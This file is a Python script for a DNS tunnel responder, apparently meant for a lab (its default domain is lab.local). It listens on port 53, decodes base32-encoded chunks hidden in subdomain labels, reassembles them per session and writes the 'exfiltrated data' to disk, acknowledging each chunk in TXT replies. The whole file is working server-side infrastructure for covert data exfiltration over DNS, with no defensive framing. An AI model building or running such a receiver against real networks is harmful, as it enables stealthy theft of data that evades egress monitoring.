#!/usr/bin/env python3
import argparse
import base64
import socket
import sys

from pktlib import build_txt_response, parse_dns

MAX_LABEL = 63


def b32decode(s):
    s = s.strip().upper()
    s += "=" * ((8 - len(s) % 8) % 8)
    return base64.b32decode(s)


def main():
    ap = argparse.ArgumentParser(description="DNS tunnel responder: listens on :53, reassembles exfiltrated data")
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=53)
    ap.add_argument("--domain", default="lab.local")
    ap.add_argument("--out", default="received_data.bin", help="where reassembled data is written")
    args = ap.parse_args()

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind((args.host, args.port))
    print("[*] DNS tunnel responder on %s:%d (domain *.tun.%s) -> %s" % (args.host, args.port, args.domain, args.out))

    sessions = {}

    while True:
        data, addr = sock.recvfrom(4096)
        dns = parse_dns(data)
        if not dns or dns["qr"]:
            continue
        qname = dns["qname"].lower()
        labels = qname.split(".")
        reply = "unknown"

        if "tun" in labels:
            t_idx = labels.index("tun")
            if labels[t_idx + 1:t_idx + 1 + len(args.domain.split("."))] != args.domain.split("."):
                reply = "not our domain"
            else:
                inner = labels[:t_idx]
                sid = inner[1] if inner[0] == "start" and len(inner) >= 3 else (inner[-1] if len(inner) >= 2 else "")
                if not sid.isalnum() or len(sid) > 16:
                    reply = "bad session"
                else:
                    sess = sessions.setdefault(sid, TunnelSession(sid))
                    if inner[0] == "start":
                        if len(inner) >= 3 and inner[2].isdigit():
                            sess.total = int(inner[2])
                            reply = "ready %d" % sess.total
                        else:
                            reply = "bad start"
                    elif inner[0] == "end":
                        reply = "done %d" % len(sess.received)
                        with open(args.out, "wb") as f:
                            f.write(sess.received)
                        print("[*] session %s complete: %d bytes -> %s" % (sid, len(sess.received), args.out))
                        del sessions[sid]
                    elif inner[0].isdigit() and len(inner) >= 3:
                        seq = int(inner[0])
                        if seq > 9999:
                            reply = "bad seq"
                        else:
                            try:
                                chunk = b32decode(inner[1])
                            except Exception:
                                reply = "bad encoding"
                            else:
                                sess.chunks[seq] = chunk
                                sess.received = b"".join(sess.chunks[i] for i in sorted(sess.chunks))
                                reply = "ack %04d (%d/%d)" % (seq, len(sess.chunks), sess.total or -1)
                    else:
                        reply = "malformed"
        else:
            reply = "not tunnel traffic"

        resp = build_txt_response(dns["tid"], dns["qname"], dns["qtype"], dns["qclass"], [reply])
        sock.sendto(resp, addr)


class TunnelSession:
    def __init__(self, sid):
        self.sid = sid
        self.total = 0
        self.chunks = {}
        self.received = b""


if __name__ == "__main__":
    main()
